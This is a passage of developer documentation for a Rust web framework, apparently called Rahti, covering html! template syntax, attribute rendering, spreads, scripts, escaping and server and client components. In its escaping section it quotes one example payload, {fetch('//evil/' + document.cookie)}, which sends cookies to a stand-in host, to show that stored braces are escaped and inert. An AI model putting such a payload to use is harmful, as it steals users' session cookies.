# Rendering and Components

## Templates

Format with `cargo rahti fmt`, which formats Rust and authored markup, and
verify with `cargo rahti fmt --check`. Use four-space nesting, separate lines for
nested elements, and wrapped long attribute lists. Keep client `{…}` and
server `@{…}` contents intact; a long expression may exceed the line width.
Keep visible spaces inside quoted text. See "Formatting authored markup" in
`configuration-and-tooling.md` for the scope and preservation rules.

A template is markup written as Rust tokens: `html! { … }`. Only a `<script>`
or `<style>` body is a string — one raw string literal. A template handed
over as a string of HTML is refused (`RAHTI_TEMPLATE_STRING`), and so is a
body written as tokens or with fewer than two `#`s (`RAHTI_SCRIPT_BODY`).
Markup that is not well formed, such as a tag never closed or an unquoted
literal attribute, is refused as `RAHTI_MARKUP`. Text is one quoted string:
words written without quotes, a bare number, and strings side by side are
refused with the string to write (`RAHTI_UNQUOTED_TEXT`). A space beside a
tag or a binding is typed inside the string, `"Hello "<b>"world"</b>`.

```rust
html! {
    <section class="card">
        <h1>@{server_title}</h1>
        <p>"Don't worry — text is a quoted string."</p>
        <button onclick={setCount(count + 1)} hidden={done}>"Clicked "{count}" times"</button>
        <script>r##"
            // Plain JavaScript: 'single quotes', `templates` and "#fff" all work.
            const [count, setCount] = pp.state(@{initial_count});
            const done = false;
        "##</script>
    </section>
}
```

The markup is tokens, so Rust tooling reads it: rust-analyzer completes,
renames and jumps to definition inside `@{…}`, a Rust error is reported on the
exact token, and `html!` works inside `macro_rules!` like any other macro.
JavaScript and CSS go in a raw string, where nothing is lexed as Rust. Two
dialects stand out from the HTML:

| Syntax | Owner | Evaluation time |
| --- | --- | --- |
| `@{rust_expression}` | Rust/Rahti | server render |
| `{javascript_expression}` | PulsePoint | browser render |

- **Text** is a quoted string, `<p>"Hello"</p>`, written to the page as it is
  — apostrophes, `#` and any punctuation included. Write every piece of text
  quoted. Several pieces sit side by
  side: `"Clicked "{count}" times"`. Whitespace between tokens is never text,
  so a space that belongs on the page goes inside the quotes. Inside the
  quotes a `<`, `>` or bare `&` is escaped for you, and a character reference
  such as `&lt;` or `&amp;` passes through as written. Write a literal brace
  as `&#123;`/`&#125;`. A quoted attribute value of an element follows the same
  rules: `title="Terms &amp; &#123;name&#125;"` is `Terms & {name}`. On a
  component's tag a quoted value is a Rust string, handed over as written, so
  write the characters themselves there: `<Card title="Terms & {name}" />`.
- **Attributes** are written as in HTML. A literal value is a quoted string,
  `class="card"`; a PulsePoint binding is a braced expression, `hidden={!open}`;
  a server value is `@{…}`, `href=@{url}`. A handler is a binding,
  `onclick={save()}` — a quoted handler is a compile error naming that form.
- **A binding is JavaScript the Rust lexer reads as tokens**, then copies
  through exactly as written. Use double-quoted strings inside one, `"a"`; a
  multi-character `'…'` string or a template literal does not lex, so logic
  that needs them belongs in the script as a named function. A backtick in
  a binding is rustc's ``unknown start of token: ` ``; write
  `"Hello "{name}` as text, `title={"Hello " + name}` in an attribute, and
  the template literal itself in the script (see "Template Literals" in
  `pulsepoint.md`).
- **`<script>` and `<style>`** bodies are always written `r##"…"##` and reach
  the browser exactly as written — quotes, `"#fff"`, `querySelector("#id")`,
  template literals and comments included. Two `#`s is the one spelling:
  `html!` refuses `r"…"` and `r#"…"#` with that form. Only a body that itself
  contains `"##` takes a third, `r###"…"###`. `@{expr}` inside a script
  renders a Rust value as JavaScript (see "Escaping and Trusted Markup"); write
  `@@{` for a literal `@{`. A body written as tokens is a compile error.
- **Comments** are Rust comments, `// …`, and are not sent to the browser.
- **A template nested in `@{…}`** is another `html!`:
  `@{Html::concat(items.iter().map(|i| html! { <li>@{i}</li> }))}`. Written
  in a file's own markup it is part of that file's template: a `{…}`
  binding or handler in it reads that file's scope and is checked against
  its script.
  Prefer a component, or build a list with no client code in Rust above the
  template. A template built above the template, or in a function, lands
  in the template that places it and reads that file's scope; see "Names a
  Block Can Read" in `pulsepoint.md`.
- **A `macro_rules!` variable** substitutes wherever the markup is tokens: a
  tag name (`<$tag>`), an attribute value (`title=$label`), text (`$text`),
  inside `@{…}`, and inside a `{…}` binding, where the rest of the binding
  stays as written:

  ```rust
  macro_rules! dot {
      ($i:literal) => {
          html! { <circle cx={points[$i]?.x} cy={points[$i]?.y} r="3"></circle> }
      };
  }

  dot!(0) // <circle cx="{points[0]?.x}" cy="{points[0]?.y}" r="3"></circle>
  ```

  The `html!` a macro writes is a template built on its own, whatever
  template the macro is called in: `points` is read in the file whose
  template the circle lands in.

  Nothing is substituted inside a string, which is Rust's rule for every
  macro: a `<script>` or `<style>` body, quoted text, and a quoted attribute
  value keep `$i` as those two characters. To pass a value into a script,
  bind it in the macro above the template, `let index = $i;`, and write the
  server value in the script, `const index = @{index};`. A repetition `$(…)*`
  inside a `{…}` binding is refused (`RAHTI_MACRO_VARIABLE`); pass the whole
  binding, braces included, as one `tt` variable — `cx=$cx`, called as
  `dot!({points[0]?.x})`. Prefer a component with typed props to a macro
  whenever the variable is a value and not a piece of syntax.

Compute values in plain Rust above the template and interpolate names
(`@{title}`, not `@{user.profile().display_name()}`): the template stays
readable, and every error — `html!`'s own or rustc's — is reported on the
token that caused it.

The two dialects also print differently. `@{…}` renders a Rust value through
`Render`, so `false` renders `false`. `Render` is implemented for `Html`,
`&str`, `String`, `char`, `bool`, the integer and float types, a reference to
any of them, and an `Option` of any of them. Any other type — a `Uuid`, a
date, a `Cow<str>` — is an unsatisfied `Render` bound at the `@{…}`:
interpolate `@{value.to_string()}`, or format the value in Rust above the
template. `{…}` serializes its result the way
React serializes a JSX child, so a `bool` or an `Option::None` seeded into the
browser renders as *nothing at all* — a correct value with no visible output.
The complete table, including the attribute rules, is under "Value Rendering"
in `pulsepoint.md`; read it before binding a value that is not a string or a
number.

## Roots, Raw-Text Elements, and Attributes

An `html!` block produces one rooted markup value. A document doctype may
precede the document root. A root layout writes `<html>` literally: a
component tag where `<html>` goes is refused (`RAHTI_DOCUMENT_ROOT`). Void elements are self-closing in authored markup.

Attribute forms:

```rust
<a href=@{url}>@{label}</a>
<input value={name} oninput={setName(event.currentTarget.value)} />
```

A PulsePoint binding is a braced expression; a server value is `@{…}`.
Rahti quotes dynamic attributes in emitted HTML, and client
expressions remain present for PulsePoint. A bare `true`, `false` or
negative number is not an attribute value — `disabled=true` is a compile
error: write `disabled=@{true}`, or the bare attribute `disabled`.

An attribute name is written as it appears in markup: letters, digits, `-`,
and `:` for a namespace prefix — `data-user-id`, `aria-label`, `xlink:href`,
`xml:space`.

### Whether an Attribute Is Written

An `@{…}` value decides whether its attribute appears at all. It is the
whole value, unquoted: inside a quoted value, `class="card @{kind}"`, it
would be text and is refused (`RAHTI_SERVER_VALUE_IN_TEXT`), so mixed text is
built in Rust.

| Value | Renders |
| --- | --- |
| anything ordinary | `name="value"` |
| `Option::None` | nothing |
| `Option::Some(v)` | whatever `v` renders |
| `true` on a boolean attribute | `name=""` |
| `false` on a boolean attribute | nothing |
| `true` / `false` anywhere else | `name="true"` / `name="false"` |

```rust
<a href=@{maybe_url}>"Profile"</a>       // no href when None
<input disabled=@{is_locked} />          // no disabled when false
<span aria-hidden=@{decorative}>"…"</span> // aria-hidden="false" when false
```

A *boolean attribute* is one HTML reads by presence, and which one that is
depends on the name — decided at compile time, not by the value's type. The
list is the HTML specification's, with `download` and `hidden`, which are
written the same way: `allowfullscreen`, `async`, `autofocus`,
`autoplay`, `checked`, `controls`, `default`, `defer`, `disabled`, `download`,
`formnovalidate`, `hidden`, `inert`, `ismap`, `itemscope`, `loop`, `multiple`,
`muted`, `nomodule`, `novalidate`, `open`, `playsinline`, `readonly`,
`required`, `reversed`, `selected`, and the three `shadowroot*` attributes.

What is *not* on it matters as much. `aria-*` attributes are enumerated:
`aria-hidden="false"` is a different thing from no `aria-hidden` at all, and
dropping it would change what a screen reader announces. So are
`contenteditable`, `draggable`, `spellcheck`, `translate` and `autocomplete`,
which read their values as words. A `bool` written on any of them renders as
the word it is.

Nothing here changes a literal: `<input required>` and `hidden="until-found"`
are written exactly as typed.

### Spreading Attributes

`@{..expr}` writes a set of attributes computed in Rust:

```rust
let extra = Attrs::new().set("id", "avatar").unset("stroke-width");

html! {
    <svg class="size-4" stroke-width="2" @{..extra}>"…"</svg>
}
```

```html
<svg class="size-4" id="avatar">…</svg>
```

Two dots, and inside `@{…}`: the server dialect, spreading a Rust value
when the page is rendered. Three dots without the `@`, `{...object}`, are the
client spread: PulsePoint spreads a JavaScript object from the block's script
in the browser, and follows it as state changes (see "Template syntax" in
`pulsepoint.md`). The two never trade places: `@{...attrs}` is refused,
`{...object}` reads only names the block's script declares
(`RAHTI_UNKNOWN_NAME`), and braces without the three dots or a second spread
on one element are refused (`RAHTI_SPREAD_SYNTAX`).

An attribute written later replaces one written earlier, in place, so where
the spread sits is what it means: after the attributes it overrides them,
before them it supplies defaults. `Attrs::unset` removes an attribute
outright, which no value can express.

`@{..expr}` takes anything implementing `Attributes`: `Attrs`, pairs in an
array, slice, `Vec` or map, and an `Option` of any of them, so a spread that
is sometimes nothing is `@{..maybe}` rather than a branch around the tag. A
`HashMap` spreads in sorted order, because markup that changes between two
runs of the same code cannot be reviewed.

Names are validated and values escaped, the same as everywhere else, braces
included: a spread value is data and never opens a client expression. A name
markup cannot carry is dropped and reported through `debug_assert!`:
development says so, and a release build serves the page without that one
attribute. A native handler name is refused the same way: a spread never
writes `onclick`, or any other `on…`, from a string value, because the
runtime would run it as JavaScript. A handler is client code, written as a
binding in `html!`.

A client component's tag takes a JavaScript object's spread, as JSX does:
`<Card {...rest} title="Hi" />` hands the component every key of `rest` as
a prop. The rules:

- each key fills a prop the component declares, and its type is checked
  against the declaration by `cargo rahti check`: `{ count: "two" }` for
  `count: Option<Prop<u32>>` is a type error at the spread;
- a spread fills only a prop a tag may leave out, an `Option<Prop<T>>`, an
  `Option<Callback<T>>` or a Rust value with a default. A prop the tag must
  pass is written by name (`RAHTI_PROP_MISSING`), since the compiler cannot
  see the object's keys;
- a prop written by name wins over the same key, wherever it is written, and
  a tag the server renders writes every Rust parameter by name, so there a
  spread fills only `Prop` and `Callback` parameters;
- `key` and `children` are the tag's own and are never spread, and a tag
  spreads one object: join two in the script, `const props = { ...a, ...b };`.

A server component renders on the server, where no JavaScript object
exists, so its tag takes no spread (`RAHTI_CLIENT_CODE_ON_SERVER_COMPONENT`).
A set of attributes computed in Rust cannot say which parameters it fills,
so `@{..attrs}` goes on no component's tag (`RAHTI_SPREAD_ON_COMPONENT`).
A server component that forwards attributes declares `attrs: Attrs`, the
caller passes `attrs=@{attrs}`, and the component spreads it on the element
it renders, `<section @{..attrs}>`. A client component holds no Rust set of
attributes: its template is sent to the browser once, and a Rust set of
attributes differs per tag, so `attrs: Attrs` on one is refused
(`RAHTI_CLIENT_PROP_TYPE`).

A prop on a component's tag is named as Rust names the parameter it fills,
or as the browser reads a `{…}` prop: `aria_label={label}` is read as
`pp.props.ariaLabel`. An HTML spelling such as `data-id` or `aria-label` is
refused on a tag (`RAHTI_COMPONENT_ATTRIBUTE`); the component writes the
attribute on its element, `aria-label={pp.props.ariaLabel}`, or takes a set
through an `attrs` prop.

Client code is written in `html!` and nowhere else: that is where it is
compiled into the application, and the browser runtime runs nothing that was
not, so a binding a component assembled from a Rust string would never run.
Combine attribute sets with `merge` and `only`:

```rust
let attrs = Attrs::new().set("title", "{not code}"); // data: braces escaped
let merged = own.merge(&caller);                     // last-wins
let aria = caller.only(|name| name.starts_with("aria-"));
```

`attrs.get("class")` and `attrs.names()` read what a caller's set carries
before a component adds to it.

`<script>` and `<style>` bodies are raw text. Browser JavaScript/CSS braces
remain literal. `@{...}` is supported inside a `<script>` (route or client component); it is
not lifted inside `<style>`.

### Class composition and Tailwind conflicts

`Attrs::merge` combines attribute sets, last attribute wins. It does not
merge the Tailwind utilities inside a `class` value. A Rust helper that
joins class strings also does not resolve CSS conflicts. In Tailwind
projects, use the existing browser `twMerge` in a compiled binding or script;
do not add a Rust merger or construct a binding by formatting a Rust string.
Pass server class data through `@{...}` in the script and bind an element
inside that script's root. For the complete example, helper availability,
and CSS-engine rules, read "Tailwind class merging: agent contract" in
`configuration-and-tooling.md`.

### Scripts

A `<script>` body is JavaScript exactly as written — comments, single
quotes, template literals and regex literals included:

```rust
html! {
    <section>
        <p>{greeting}</p>
        <script>r##"
            // Comments stay.
            const name = @{user.name};
            const [greeting, setGreeting] = pp.state(`Hello, ${name}!`);
            const color = "#4f46e5";
        "##</script>
    </section>
}
```

A bare `<script>` is its file's script: a route file's, or a client
component's. `html!` compiles it when the application is built, and the
template carries only an empty element naming it,
`<script pp-script="…" pp-data='[…]'></script>`; the browser runtime runs the
compiled function from the client registry. JavaScript that is not valid is a
compile error on the template.

In a route file's script each `@{expr}` is a server value. Its value is written as JSON into the
element's `pp-data`, and the compiled script reads it where the `@{…}` stood,
so an `@{…}` goes where a JavaScript value goes — `const name =
@{user.name};`, `pp.state(@{count})` — never inside a string literal or
as part of a name. Write `@@{` for a literal `@{`. In a client component's
script, `pp.props.name` reads a declared parameter directly, and `@{expr}`
works out a server value per tag and hands it on the tag as a prop (see "Server and Client Components"). A data block, `<script type="application/json">` or
`<script type="application/ld+json">`, is not a component script. It holds
either text, `r##"…"##` (with `@{…}` rendered in place), or one Rust value,
`@{data}`, written as JSON; any JavaScript binding in it is refused
(`RAHTI_DATA_SCRIPT`). Code the browser loads is imported by
`public/js/app.js`; keep large modules in `public/js/` and load them with
`import()`.

### What `@{…}` Accepts

A value of a type `@{…}` cannot write is a compile error that names the form
to write, and ends with the `cargo rahti explain` command for it.

| Place | Accepts | Anything else |
| --- | --- | --- |
| Markup and attribute values, `<p>@{value}</p>`, `title=@{value}` | a string, a number, a `bool`, a `char`, `Html`, an `Option` of one | `@{value.to_string()}`, a field of it, or `Html::concat(…)` for a list (`RAHTI_RENDER`) |
| A `<script>`, `const row = @{value};` | any value whose type implements `serde::Serialize`: a string, a number, a `bool`, a `char`, a struct, a `Vec`, a map, an `Option` of one | derive `serde::Serialize` on the type (`RAHTI_RENDER_JS`) |
| A spread, `<div @{..value}>` | `Attrs`, an array, slice, `Vec` or map of `(name, value)` string pairs, an `Option` of one | name the attribute: `title=@{value}` (`RAHTI_SPREAD`) |

```rust
pub struct Row {
    pub name: String,
}

// error: `Row` cannot be written into a `<script>` with `@{…}`
//        add `#[derive(serde::Serialize)]` to `Row`
const row = @{row};

// compiles once the struct derives it
#[derive(serde::Serialize)]
pub struct Row {
    pub name: String,
}
const row = @{row};
```

`@` marks Rust in every place a template takes it: `<p>@{name}</p>`,
`title=@{name}`, `<Badge text=@{name} />` and `const rows = @{rows};` are
all the same server value, worked out once on the server. A bare `{…}` is
always JavaScript, evaluated in the browser.

rustc underlines the value the error is about: the expression between the
braces in markup, in an attribute and in a spread. A value in a `<script>`
is inside one string, so its error is reported at the line that script's
`r##"` opens on, and names the type that was written.

## Escaping and Trusted Markup

Rust strings and values are escaped in text and attribute position. Attributes
also escape quotes. Braces are escaped too, as `&#123;` and `&#125;`, so a
stored value such as `{fetch('//evil/' + document.cookie)}` shows as text and
never even looks like a binding. The escaping is what protects it: the browser
runtime never compiles template text, but a live `{…}` it finds is still
looked up: a bare name reads the scope's state, and the exact source of a
compiled binding runs that binding.

- `Html::escape(text)` creates safe text markup.
- `Html::from_raw(raw)` trusts the caller completely; use only with sanitized
  or framework-authored markup. Its braces are not escaped, and the runtime
  evaluates a `{…}` in it when that is a bare name in scope or the exact source
  of a binding some template compiled — so never pass request data through it.
  A template has no `dangerouslySetInnerHTML` attribute
  (`RAHTI_INNER_HTML`).
- `Html::empty()` represents no output.
- `Html::concat(iter)` joins several `Html` fragments in order.
- `Option<T: Render>` renders its value or nothing.

The values of a route file script's `@{…}` arrive as JSON: integers, floats and
booleans as numbers and booleans, strings and `char`s as JSON strings,
`Option::None` and a non-finite float as `null`, and structs, maps and lists
as objects and arrays. In a typed `<script>` the same text is written in
place, with `<` neutralized so a value cannot close the script.

A `{…}` inside quoted text or a quoted attribute value is a compile error when
it holds a JavaScript expression — `"Hi {name}"`, `class="row {active}"` —
because the runtime would read it as code no template compiled. Write the
binding outside the quotes: `"Hi "{name}`, `class={"row " + active}`. Braces
around anything that is not an expression are text
(`data-config="{&quot;a&quot;: 1}"`). To show a brace as text, use a brace
character reference such as `"&#123;user&#125;"`; the macro protects it so the
browser runtime does not treat it as a binding.

A dollar sign before a binding is a dollar sign and a binding: `"$"{price}`
renders `$10.00`, as does a value ending in `$`, as in `@{symbol}{price}`, and
a reference such as `"&#36;"{price}`. PulsePoint keeps a `${…}` it reads in a
loop row as literal text, so `html!` writes the sign as a binding of its own,
`{"$"}{price}`, which compiles into the client registry like any other. To show
the placeholder itself, write `"$&#123;price&#125;"`.

A template reaches the browser as text inside the page's description, which
the runtime reads with its own scanner rather than the HTML parser, so a
value's braces are escaped one layer, `&#123;`, and a brace reference
written in the markup is shown as a brace. `<head>` is served as written and
parsed once, and shows `&#123;` as a brace too.

That holds in a form field. Stored text goes in as `<input value=@{text} />`
or `<textarea>@{text}</textarea>`, braces and all: the field shows it as it
was stored, submits it unchanged, and keeps what the user types.

## Components

A component is an ordinary PascalCase Rust function, in a snake_case file
under `src/components/`: `Card` in `card.rs`, `NodeCard` in `node_card.rs`.
The file's name is its module's, so the build refuses `NodeCard.rs` and names
the file to rename it to.

```rust
use crate::rahti::{Html, component, html};

#[component]
pub fn Card(title: &str, children: Html) -> Html {
    html! {
        <section>
            <h2>@{title}</h2>
            @{children}
        </section>
    }
}
```

Call it as a tag. A tag name starting with a capital letter is a component
(no HTML tag starts uppercase) and its attributes name the function's
parameters:

```rust
<Card title="Profile">
    <p>"Ada"</p>
</Card>
```

Every component is written this way, by its function's name, whether it
renders on the server or in the browser (see "Server and Client Components"
below). The tag resolves to the PascalCase item in scope, so the file's own
`use` is what a tag names: `use rahti_ui::Button;` makes `<Button>` that
component, and an aliased import (`use lib::Button as Installed;` →
`<Installed … />`) carries it along. A tag no item answers is rustc's
"cannot find type" at the tag.

A tag writes its values as TSX does: text quoted, everything else in
braces. Text is `title="Profile"`. A number or a `bool` is a braced
literal, `count={3}`, `offset={-3}`, `ratio={1.5}`, `open={false}`, and a
bare prop is the shorthand for `{true}`: `<Card wide>` passes `wide: true`.
A literal means the same in Rust and in JavaScript, so it fills a Rust
parameter (`count: u32`) and a `Prop<u32>` alike; a float parameter takes a
float literal, `{1.0}`. An unbraced `count=3` or `open=false` is refused
(`RAHTI_UNBRACED_LITERAL`), and so is a number the browser would read
otherwise, `{0xff}`, `{3u8}` or `{1e3}`. `@{expr}` passes any Rust
expression. Any other `{…}` on a tag is client code handed to a client
component; see "Server and Client Components".

A tag passes a value the way the call would: a `&str` parameter takes
`@{&title}` where `title` is a `String`, and a `&[T]` parameter takes
`@{&rows}` where `rows` is a `Vec<T>` or an array. A value of another type is
reported at that value: `count=@{row}` for `count: u32` is
`mismatched types`, underlined at `{row}`.

A tag takes its props by value, as a call takes its arguments. A value the
template reads once is moved into its tag; one it reads again, at a second
tag or in its markup, is handed to each tag as a clone, so
`<Card item=@{item} />` may be written twice with one `item`. Its type is
then `Clone`, as a struct a template reads is.

A prop is written on the tag by its parameter's name, also when that name is
a Rust keyword: `<Input type="number" />`, `<Label for="email" />`. The raw
identifier belongs only in the component's declaration and body,
`r#type: &str` and `@{r#type}`, and never on the tag, where `html!` refuses
`r#type="number"` (`RAHTI_RAW_PROP_NAME`):

```rust
use crate::rahti::{Html, component, html};

#[component]
pub fn Input(r#type: &str, name: &str) -> Html {
    html! {
        <input type=@{r#type} name=@{name} />
    }
}
```

```rust
<Input type="number" name="quantity" />
```

The tag form is compile-time sugar over the function call. `Card` is still an
ordinary function, and the call form is what expression contexts use: a
loop, a condition, a `map`:

```rust
@{Html::concat(users.iter().map(|user| Card(&user.name, Html::empty())))}
```

An omitted prop takes its type's `Default` (`""`, `false`, `0`, `None`,
`Html::empty()`), so a forgotten prop compiles and renders that default.
Every parameter's type therefore has a `Default`, passed or omitted, and
`#[component]` checks each one at its type: a parameter whose type has none
is `Default` not implemented, "required by a bound in
`a_tag_may_leave_out_this_prop_so_its_type_has_a_default`", at that
parameter. Derive `Default` on a struct a component takes. A parameter such
as `&User`, `&Vec<T>` or `impl Fn` has none: declare it as an `Option`
(`user: Option<&User>`, passed as `user=@{Some(&user)}`), or call the
component with the call form. `cargo rahti check` says the same beside
rustc's error.
The other prop mistakes fail with rustc's ordinary struct-literal errors: an
unknown one is "no field named", a doubled one is "specified more than
once". Behind the tag, `#[component]` generates a hidden props struct
sharing the function's name; the one `use` that imports the component
imports both.

Rules (`RAHTI_COMPONENT_FORM`):

- use `#[component]` with no arguments, on a free function;
- name the function in PascalCase: the capital is what makes a tag resolve
  to it;
- return `Html`, and end every branch in the `html!` value being returned;
- take props as normal typed Rust arguments, and children as
  `children: Html`;
- keep one root: a literal element, or for a server component also a single
  component tag (see "Composition") or a `<>…</>` fragment (see
  "Fragments").

## Server and Client Components

A component is one of two kinds, decided by what its template holds:

| Kind | Its template | Where it renders | Its tag |
| --- | --- | --- | --- |
| server component | no `<script>`, no `pp.props` read | on the server, into the markup of the template that places it | Rust props only |
| client component | a `<script>`, or a `pp.props` read | in the browser, from one definition | Rust props, `{…}` client props, callbacks, `key`, `pp-ref` |

Both are written the same way and called the same way, `<Card … />`. A
component becomes a client component the moment its template gains a
`<script>` or reads `pp.props`, and nothing else is written differently.

### Reusing fixed markup

Rahti prepares fixed markup on first use in release builds. For example,

```rust
#[component]
pub fn Logo() -> Html {
    html! { <strong>"Store"</strong> }
}

pub fn heading(name: &str) -> Html {
    html! { <header><Logo /><span>@{name}</span></header> }
}
```

The logo can be shared while each call escapes the current name. The
compiler recognizes fixed markup and eligible argument-free tags. A Rust
statement, computed value or omitted parameter with a default can do work
on every call. An empty argument list alone does not establish reuse.
Debug builds keep these placements live for template patches.

Browser bindings and event handlers can appear in prepared markup. Each
instance still owns its browser state. Rahti prepares the JSON of an
immutable client definition with its direct imports once per process.
A definition that composes server calls still runs those calls for the
response. A fixed page can also reuse its initial HTML projection.

For eligible mixed templates the release compiler separates fixed runs
from one to four Rust text or whole-attribute writes. In the heading above,
the logo and surrounding markup can be prepared once. Each call still
evaluates the name in source order and escapes it through `Render`.
The shared plan contains only fixed markup, its imports, JSON-escaped
bytes and eligible first-paint HTML. Request values stay in the current
response. JavaScript bindings still belong to PulsePoint.

Eligible server tags with props and explicit children can carry their
plans into the parent. Rahti combines their fixed runs and adjusts the
positions of their values. Each parent placement remembers one child
structure. A different branch renders normally. The parent still calls
the component function and any default or request-dependent Rust logic.

The combined plan holds up to four dynamic writes in 65,535 bytes of
markup. Spreads, script data, opaque child HTML, changed literal ranges
and larger compositions keep the full template path. Parser-sensitive
boundaries can still use prepared JSON while the initial HTML goes
through the complete sanitizer. See "Visibility-based hydration" in
`pulsepoint.md` for delaying a projected component’s browser work.

This optimization needs no page cache policy and does not skip the
route handler, access checks or request-specific data.

### Server components

A server component runs in Rust when its tag is rendered: any Rust works in
it, a `match`, a loop, a formatted date. Its markup lands in the template of
the file that places it, so a `{…}` binding in it reads that file's scope,
as if it had been written there. A badge that writes its `text: &str` into
a `<span>` is a server component, and a hundred of them in a list cost a
hundred spans and nothing else.

A server component has no scope of its own, so its tag takes no `{…}`, no
`key` and no `pp-ref` (`RAHTI_CLIENT_CODE_ON_SERVER_COMPONENT`; the compiler
reports the tag as failing `rahti::client::TakesClientCode`). Pass a server
value as `@{value}`, write the binding in the markup it places, or give the
component a `<script>`:

```rust
<Card title={heading} />   // refused: Card has no scope to evaluate it in
<Card title=@{heading} />  // a Rust value
```

A server component's markup holds no `<script>`
(`RAHTI_SCRIPT_IN_SERVER_MARKUP`): it renders inside whichever file places
it, and a `<script>` belongs to a file. The same holds for a helper's
`html!`, built in a `let` or a function.

### Client components

On a full load, the component tag initially wraps its children. For an
empty tag with a fixed leaf definition, Rahti can also project a safe
initial view inside the tag. Eligible markup includes ordinary text,
containers and explicit `type="button"` buttons. Slots, nested components,
loops, resource loads and input controls stay on the normal mount path.
The runtime owns the `pp-ssr` marker. Matching elements can retain their
identity while each host receives fresh props and independent state.

In a versioned production build, immutable client templates and their
import maps are part of the public client module. Treat their literal
content like browser JavaScript, including on private routes. Keep private
values in authorized server responses. Server composition, per-instance
props and route data stay in the route response. Development and static
export provide inline definitions for self-contained route descriptions.

If the definition starts with a `div` whose first child is the default slot and
whose class comes directly from a compiler-generated Rust value, Rahti
puts that resolved class on the tag for the first paint. This keeps layouts
such as a flex sidebar in place until PulsePoint mounts the wrapper.
The server does not evaluate JavaScript expressions.

A client component is sent to the browser once, as its definition, and the
runtime renders every instance of it there. `html!` writes the definition
and, wherever the component is placed, its tag: `x-` and the function's name
in kebab case, so `DialogContent` is `<x-dialog-content>`. That tag is what
the inspector, a component's scoped `<style>` and a runtime message show; it
is never authored (`RAHTI_CLIENT_COMPONENT_NAME`), and a client component's
name is ASCII words so the tag names it back. Its definition key is its file
and function, `src/components/ui/dialog.rs#DialogContent`, and a runtime
message names it as `<x-dialog-content> (src/components/ui/dialog.rs#DialogContent)`.

```rust
use crate::rahti::client::Callback;
use crate::rahti::{Html, component, html};

#[component]
pub fn Counter(label: &str, start: i32, on_change: Callback<i32>) -> Html {
    html! {
        <div class="counter">
            <span>@{label}": "{count}</span>
            <button type="button" onclick={bump()}>"+"</button>
            <script>r##"
                const [count, setCount] = pp.state(pp.props.start);

                function bump() {
                    setCount(count + 1);
                    pp.props.onChange(count + 1);
                }
            "##</script>
        </div>
    }
}
```

```rust
<Counter label="Visits" start={3} on_change={(n) => setTotal(n)} />
// renders <x-counter label="Visits" start="{3}"> and the callback
```

Its parameters are its props, every one of them, as a React component's
props type is: the signature is the whole contract, and the compiler holds
each tag to it.

- **A parameter's type says how a tag passes it**:

  | Parameter | Passed on the tag | Read in the component |
  | --- | --- | --- |
  | `label: &str`, `start: i32`, a `Serialize` struct | `label="Visits"`, `start={3}`, `label=@{name}` | `@{label}`, `pp.props.label` |
  | `value: rahti::client::Prop<String>` | `value={email}`, worked out in the writer's scope | `pp.props.value` |
  | `on_change: rahti::client::Callback<i32>` | `on_change={(n) => setTotal(n)}`, `on_change={setTotal}` | `pp.props.onChange(n)` |
  | `children: Html` | the markup between the tags | `@{children}` |

  A value the server knows serializes (`&str`, a number, a `bool`, a slice
  or `Vec`, an `Option`, a `Serialize` struct); anything else is refused
  (`RAHTI_CLIENT_PROP_TYPE`). A string is the attribute's text; anything
  else is written as a JSON binding, `start="{3}"`, which the runtime reads
  as that value and runs nothing to read. Markup is not a prop: take it as
  `children: Html`.
- **A `Prop` or a `Callback` is one its tag has to pass**: leaving it out
  stops the build at the tag (`RAHTI_PROP_MISSING`). In an `Option`,
  `value: Option<Prop<String>>` or `on_close: Option<Callback>`, a tag may
  leave it out, and the component reads it as possibly missing,
  `pp.props.value ?? ""`, `pp.props.onClose?.()`. A value the server knows
  may be left out and is then its type's default.
- **A tag passes nothing else**: a name no parameter has is a compile
  error at the tag, `` struct `Counter` has no field named `titel` ``, and a
  `{…}` handed to a value the server knows is refused, ``this tag hands it a
  `{…}` binding``: declare it `Prop<T>`.
- **The component reads nothing else**: a `pp.props.name` no parameter
  declares is refused in the component (`RAHTI_PROP_UNDECLARED`).
- **A parameter is sent under its browser name**: `user_name` is the
  attribute `user-name`, read as `pp.props.userName`.
- **In its markup and component `<script>`, `@{param}` reads a parameter**, as a
  server component's would, and the browser reads it from the tag. Any other
  `@{expr}` is worked out on the server for each tag (with any `let` statements
  above `html!`) and handed on the tag as a prop of its own:
  `@{initials(user_name)}` runs in Rust where the tag renders.
- **Its script reads `pp.props.name`** for declared parameters and may use
  `@{expr}` for server-computed values; `@{..attrs}` on an element and `@{…}`
  in a data `<script>` are refused (`RAHTI_SERVER_VALUE_IN_CLIENT`): spread
  `{...pp.props.rest}` or pass the value as a prop instead.
- **`pp.props` is typed from the parameters, and from nothing else**:
  `start: i32` is a `number`, `label: &str` a `string`, `value:
  Prop<String>` a `string`, `on_change: Callback<i32>` a function of one
  `number`, and a name no parameter declares is a type error. A script that
  declares its own `@typedef … Props` is refused (`RAHTI_PROPS_TYPEDEF`);
  see "Typed props" in `pulsepoint.md`.
- **A server component takes no `Prop` or `Callback`**: it has no browser
  scope to read one in (`RAHTI_BINDING_ON_SERVER_COMPONENT`). Give it a
  `<script>` or read the value with `pp.props`, and it is a client
  component.

A client component is one template:

- **One element is its root.** Its tag renders it, and its script goes
  inside it. A `<>…</>` root is refused; wrap the siblings in one element (a
  `<td>`, a `<tr>`, a `<g>` where the parent needs one).
- **One `html!`.** A function that returns one template or another by a
  Rust condition has no one template to send (`RAHTI_CLIENT_TEMPLATES`): the
  browser chooses, with `hidden={…}` or a `<template pp-for>`.
- **Its own `<style>`** is adopted once and scoped to its tag
  (`@scope (x-counter) { … }`), so `.label` in it styles only this
  component. Scoping needs a browser with `@scope`; see `stability.md`.
- **Its markup can place server and client components.** A nested client
  component must be able to render from browser props alone. If its
  function computes a value for each tag, place it from a page, layout
  or server component.

### Server components inside a client template

Write an icon, badge or wrapper by its Rust name. The event belongs to the
button and the count to the enclosing script. The badge only supplies HTML.

```rust
#[component]
pub fn Badge(children: Html) -> Html {
    html! { <span class="badge">@{children}</span> }
}

#[component]
pub fn Cart() -> Html {
    html! {
        <button onclick={setCount(count + 1)}>
            "Add to cart "
            <Badge>{count}</Badge>
            <script>r##"
                const [count, setCount] = pp.state(0);
            "##</script>
        </button>
    }
}
```

- A call with no props or literal props, such as `<Search class="size-4" />`,
  runs in Rust as the server prepares the enclosing template for this
  response. All instances of that template share its output. The browser
  mounts it with the client component. It adds no custom element for the
  server call. Inside a `pp-for` the browser repeats the resulting markup.
- Children keep their writer's scope. They can read state and row values,
  call handlers and place more components. Put `{count}` between the tags
